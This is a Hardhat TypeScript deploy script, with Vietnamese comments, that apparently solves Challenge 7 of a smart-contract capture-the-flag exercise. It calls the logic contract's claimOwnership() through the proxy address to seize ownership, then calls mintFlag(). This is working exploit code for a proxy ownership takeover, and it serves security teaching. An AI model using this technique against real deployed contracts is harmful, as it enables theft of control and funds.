import { HardhatRuntimeEnvironment } from "hardhat/types";
import { DeployFunction } from "hardhat-deploy/types";
import { Contract } from "ethers";

const solveChallenge7: DeployFunction = async function (hre: HardhatRuntimeEnvironment) {
  const { deployer } = await hre.getNamedAccounts();
  const signer = await hre.ethers.getSigner(deployer);

  console.log("🏁 Solving Challenge 7...");

  // Lấy contract Challenge7 (Proxy)
  const challenge7: Contract = await hre.ethers.getContract("Challenge7", signer);
  // Lấy ABI của contract Challenge7Delegate (Logic)
  const delegateAbi = (await hre.deployments.get("Challenge7Delegate")).abi;

  // === TẤN CÔNG ĐỂ CHIẾM QUYỀN ===
  console.log("1. Creating a contract instance of the Logic, but pointing it at the Proxy's address...");

  // Đây là bước quan trọng: chúng ta "lừa" ethers.js bằng cách sử dụng ABI của Logic
  // nhưng tương tác với địa chỉ của Proxy.
  const proxyAsLogic = new Contract(await challenge7.getAddress(), delegateAbi, signer);

  console.log("2. Calling 'claimOwnership()' through the Proxy...");
  const takeoverTx = await proxyAsLogic.claimOwnership();
  await takeoverTx.wait();

  // Kiểm tra lại để chắc chắn
  const newOwner = await challenge7.owner();
  console.log(`Ownership successfully taken! New owner is: ${newOwner}`);

  // === MINT FLAG VỚI QUYỀN MỚI ===
  console.log("3. Calling 'mintFlag()' as the new owner...");
  const mintTx = await challenge7.mintFlag();
  await mintTx.wait();

  console.log("🎉 Challenge 7 solved successfully!");
};

export default solveChallenge7;
solveChallenge7.tags = ["solution7"];
